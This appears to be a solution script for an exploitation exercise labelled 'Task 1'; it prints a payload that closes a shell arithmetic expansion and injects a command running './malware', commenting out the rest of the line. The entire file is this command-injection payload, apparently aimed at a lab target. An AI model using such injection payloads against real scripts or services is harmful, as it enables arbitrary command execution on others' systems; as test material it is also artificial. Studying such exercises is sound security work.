#!/usr/bin/env python3
"""Task 1: close the arithmetic expansion and run the supplied local marker."""
import sys

payload = b"1));./malware;#\n"
sys.stdout.buffer.write(payload)
